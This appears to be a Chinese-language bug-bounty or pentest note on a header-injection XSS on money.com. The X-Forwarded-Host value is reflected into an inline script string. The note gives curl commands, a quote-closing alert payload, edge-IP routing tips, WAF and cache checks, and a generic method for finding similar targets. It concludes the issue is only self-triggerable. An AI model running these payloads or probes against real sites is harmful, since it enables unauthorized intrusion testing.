# money.com rs 应用 X-Forwarded-Host → 内联脚本 page_id 单引号闭合（注入原语成立，但升级路径已证否）

## 0. 一句话结论
- **成立**：rs（Rails）应用把 `X-Forwarded-Host` 原样拼进内联 `<script>` 的 `page_id: '...'` 单引号字符串，`/branded/*` 与 `/pr/*` 都命中，单引号可闭合并执行任意 JS。
- **不成立（别浪费时间）**：这个 HTML 在 CloudFront 和 Cloudflare 两层都不缓存，持久缓存投毒不存在；Cloudflare WAF 对含引号 / 非 `*.money.com` 的 XFH 直接 managed challenge，普通访问者拿不到注入值。只能"自己控制请求头自己触发"，属 self-XSS 级。
- **别和另一条混淆**：Element CMS 用户服务（`/user/api/*`）实测 XFH 零回显（见 knowledge 中 Element CMS 密码重置负面对照）；只有 rs 应用（`/branded/*`、`/pr/*`）才反射。

## 1. 前置条件
1. 目标前置 CloudFront（本例边缘 13.33.67.115），且**必须直连边缘**：本机挂代理时用 `--noproxy '*'`，否则会走到别的出口/Cloudflare 分支。
2. 回源应用是同一个 Rails 渲染的落地页族：`/branded/splash/*`、`/pr/<id>`。
3. 判"能否升级"还要看两层缓存与 WAF —— 见 §4。

## 2. 复现
### 2.1 基线
```bash
curl -sS --noproxy '*' --resolve money.com:443:<EDGE_IP> \
  'https://money.com/branded/splash/simple_survey?company_alias=<ALIAS>&vertical_alias=<V>' \
  -o base.html -w '%{http_code} %{size_download}\n'
```

### 2.2 注入
```bash
curl -sS --noproxy '*' --resolve money.com:443:<EDGE_IP> \
  -H "X-Forwarded-Host: a';alert(document.domain);//" \
  'https://money.com/branded/splash/simple_survey?company_alias=<ALIAS>&vertical_alias=<V>' | grep -n "page_id"
```
成立回显（单引号未转义、字符串被闭合）：
```
page_id: 'a';alert(document.domain);///branded/splash/simple_survey?company_alias=<ALIAS>&vertical_alias=<V>',
```
`/pr/<n>` 同样命中：
```
page_id: 'a';alert(document.domain);///pr/1',
```
> `//` 必需：page_id 后面紧跟路径串，不注释掉会语法错误。

### 2.3 必做对照（证明只有 XFH 被信任）
```bash
# 同值放别的头里 → 与基线逐字节一致、正文无注入串
-H "X-Host: a';alert(document.domain);//"
-H "Forwarded: host=a';alert(document.domain);//"
-H "X-Forwarded-Proto: https"
# Host 覆盖 → CloudFront 直接拒
-H 'Host: evil.example'   # → 403 Bad request
```

## 3. 影响面判定（为什么只能算低危）
- XFH 只落在 `page_id` 一个字段，正文里**没有**任何 script/iframe/canonical/preconnect 会跟着这个值去加载外部资源。
- 实测 `X-Forwarded-Host: <COLLECTOR_HOST>` 时该域在整页只出现 1 次（page_id 本身），无法仅靠 XFH 让页面挂 0x0 外部帧。
- 即：想拿到脚本执行，验证者必须自己发这个请求头 → 自触发，不可投递给第三方。

## 4. 升级路径证否（必须实测这两项再收手）
### 4.1 缓存层
```bash
# CloudFront 直连：同一 URL 连续复取
curl -sS -D - -o /dev/null --noproxy '*' --resolve money.com:443:<EDGE_IP> '<URL>'
```
期望（=不可投毒）：`x-cache: Miss from cloudfront`、无 `Age`、`cache-control: max-age=0, private, must-revalidate`。
```bash
# 经 Cloudflare 复取
curl -sS -D - -o /dev/null '<URL>'   # cf-cache-status: DYNAMIC
```
对照组：`/` → `cf-cache-status: HIT`, `public, max-age=14400`, 有 Age —— 说明该站有缓存能力，但这张 HTML 明确不缓存。

### 4.2 WAF 层
```bash
-H "X-Forwarded-Host: a';alert(1);//"      # → 403 cf-mitigated: challenge
-H "X-Forwarded-Host: evil.example"        # → 403 cf-mitigated: challenge
-H "X-Forwarded-Host: money.com"           # → 200
```
即：经 Cloudflare 链路时，能过 WAF 的 XFH 值本身无害；带引号/外部域的值到不了源站。

## 5. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 响应里没有 page_id / 大小完全等于基线 | 挂了代理，请求走了 Cloudflare 分支或别的边缘 | 加 `--noproxy '*'` + `--resolve` 直连边缘 |
| 403 / cf-mitigated: challenge | XFH 含引号或非 money.com 域，被 Cloudflare WAF 拦 | 直连 CloudFront 边缘复测，或在结论里注明"仅直连边缘可证" |
| 403 Bad request | 改了 `Host` 头 | 保留 `Host: money.com`，只改 XFH |
| 打 /pr/ 没有 page_id | 该 id 的模板分支不同 | 换 `/pr/1`、`/branded/splash/simple_survey` 等其它路由 |
| 有回显但不是自己的值 | 应用回落默认租户（如 XFH 填外部域时） | 用单引号闭合型 payload 判定，不要用纯域名判定 |

## 6. 同类目标的通用找法
1. 先确认回源框架：`Server`/`x-powered-by`/cookie 名（本类 rs 应用用 `_ca_session` 一类）→ 判断是否 Rails/含 `page_id`/`tracking` 内联配置块。
2. Grep 落地页正文里的内联配置：`page_id:`、`CA_TRACKING_RAW_DATA`、`window.__` 之类，看哪个值受 `X-Forwarded-Host` 影响。
3. 只改 XFH 一个头做差分（响应长度 + 目标字段 grep），别的头做对照，避免把 CDN 归一化当反射。
4. 报之前先跑 §4：**不缓存 + WAF 挡引号 = 只报注入原语，不报缓存投毒/大规模投递**。
